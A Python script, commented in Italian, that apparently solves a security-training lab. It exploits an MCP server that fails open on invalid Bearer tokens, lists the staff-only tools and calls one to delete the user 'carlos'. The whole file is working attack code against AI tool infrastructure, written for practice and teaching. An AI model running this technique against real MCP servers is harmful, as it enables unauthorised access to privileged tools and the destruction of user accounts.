#!/usr/bin/env python3
"""
LAB 4 — MCP server authentication fails open

Obiettivo: eliminare l'utente carlos sfruttando la gestione fail-open dei token non riconosciuti.

Vulnerabilità: quando il server riceve un Bearer token non valido,
invece di rifiutare la richiesta ricade su un'identità staff di default,
esponendo i tool riservati (list_users, delete_user).

Uso:
    python lab4_auth_fails_open.py https://<ID>.web-security-academy.net
"""

import argparse
import json
import re

import requests

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def parse_mcp(resp):
    """Estrae il payload JSON-RPC dalla risposta (JSON o SSE)."""
    text = resp.text
    data_lines = [l[5:].strip() for l in text.splitlines() if l.startswith("data:")]
    payload = data_lines[-1] if data_lines else text
    try:
        return json.loads(payload)
    except ValueError:
        return {"_raw": text}


def mcp(session, base, body, auth=None):
    """Invia una richiesta JSON-RPC all'endpoint /mcp con eventuale Bearer token."""
    headers = dict(MCP_HEADERS)
    if auth is not None:
        headers["Authorization"] = "Bearer " + auth
    resp = session.post(base + "/mcp", headers=headers, data=json.dumps(body))
    return resp, parse_mcp(resp)


def tool_text(parsed):
    """Restituisce il testo dei contenuti o l'errore JSON-RPC."""
    res = parsed.get("result")
    if res and "content" in res:
        return "\n".join(c.get("text", "") for c in res["content"])
    return json.dumps(parsed.get("error", parsed))


def web_login(session, base, username, password):
    """Esegue l'autenticazione web gestendo il token CSRF."""
    page = session.get(base + "/login").text
    m = re.search(r'name="csrf" value="([^"]+)"', page)
    if not m:
        raise RuntimeError("Token CSRF non trovato nella pagina di login")
    data = {"csrf": m.group(1), "username": username, "password": password}
    return session.post(base + "/login", data=data)


def read_api_key(session, base):
    """Estrae la API key dalla pagina /my-account dell'utente autenticato."""
    acct = session.get(base + "/my-account").text
    m = re.search(r"API Key is:\s*([A-Za-z0-9]{20,})", acct)
    if not m:
        raise RuntimeError("API key non trovata su /my-account (login fallito?)")
    return m.group(1)


def lab_status(session, base):
    """Verifica lo stato del laboratorio ('solved', 'notsolved', 'unknown')."""
    home = session.get(base + "/").text
    m = re.search(r"widgetcontainer-lab-status is-(solved|notsolved)", home)
    return m.group(1) if m else "unknown"


def rpc_initialize(rid=1):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "demo-exploit", "version": "1.0"},
        },
    }


def rpc_tools_list(rid=2):
    return {"jsonrpc": "2.0", "id": rid, "method": "tools/list", "params": {}}


def rpc_tools_call(name, arguments, rid=3):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments},
    }


def find_tool(tools, keywords, required_params=None):
    """Individua il tool più adatto cercando le keyword nel nome/descrizione e
    verificando (se richiesto) che lo schema esponga certi parametri, invece di
    fare affidamento su un nome di tool hardcoded.

    tools: lista di oggetti tool da tools/list (ognuno con name/description/inputSchema).
    keywords: termini (case-insensitive) da cercare in nome e descrizione.
    required_params: parametri che lo schema del tool deve esporre, se indicati.
    """
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (required_params and not keywords):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"Nessun tool trovato per keyword={keywords} required_params={required_params}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Più tool candidati a pari punteggio: {best} -> uso '{best[0]}'")
    return best[0]


INVALID_TOKEN = "invalidtoken123"


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 4 - auth fails open")
    ap.add_argument("url", help="URL base del lab")
    ap.add_argument("--user", default="wiener", help="username web (default: wiener)")
    ap.add_argument("--password", default="peter", help="password web (default: peter)")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Passo 1: autenticazione web e recupero della API key di riferimento.
    print("[*] Login web come", args.user, "e lettura API key ...")
    web_login(s, base, args.user, args.password)
    valid_key = read_api_key(s, base)
    print(f"    API key valida di {args.user}: {valid_key}")

    # Passo 2: verifica del comportamento fail-open confrontando tre stati di autenticazione.
    print("\n[*] Prova del fail-open su initialize:")
    r_none, _ = mcp(s, base, rpc_initialize(), auth=None)
    r_valid, _ = mcp(s, base, rpc_initialize(), auth=valid_key)
    r_inval, _ = mcp(s, base, rpc_initialize(), auth=INVALID_TOKEN)
    print(
        f"    a) senza token      -> HTTP {r_none.status_code}  (atteso 401, rifiutato)"
    )
    print(f"    b) API key valida   -> HTTP {r_valid.status_code}  (normale)")
    print(
        f"    c) token INVALIDO   -> HTTP {r_inval.status_code}  (se 200 = FAIL OPEN)"
    )

    if r_inval.status_code != 200:
        print("[!] Il token invalido non è stato accettato — fail-open non confermato.")
        return

    # Passo 3: enumerazione dei tool esposti con il token non valido e individuazione
    # dinamica di quelli riservati (niente nomi hardcoded).
    _, tools_resp = mcp(s, base, rpc_tools_list(), auth=INVALID_TOKEN)
    tools = tools_resp.get("result", {}).get("tools", [])
    names = [t["name"] for t in tools]
    print(f"\n[+] Tool visibili col token invalido: {names}")

    list_tool = None
    try:
        list_tool = find_tool(tools, ["list", "user"])
    except RuntimeError:
        pass
    delete_tool = find_tool(
        tools, ["delete", "remove", "user"], required_params=["username"]
    )
    print(
        f"    -> tool staff individuati: list='{list_tool}' delete='{delete_tool}' "
        "-> fail-open confermato."
    )

    # Passo 4: rimozione dell'utente target tramite il tool riservato.
    print(f"\n[*] {delete_tool}(carlos) con il token INVALIDO ...")
    _, res = mcp(
        s,
        base,
        rpc_tools_call(delete_tool, {"username": "carlos"}, rid=4),
        auth=INVALID_TOKEN,
    )
    print(f"    risposta del tool: {tool_text(res)}")

    status = lab_status(s, base)
    print(f"[+] Stato del lab: {status}")
    if status == "solved":
        print("\n==> LAB 4 RISOLTO: carlos eliminato con un token non valido.")
    else:
        print("\n[!] Lab non ancora 'solved' — verifica manualmente.")


if __name__ == "__main__":
    main()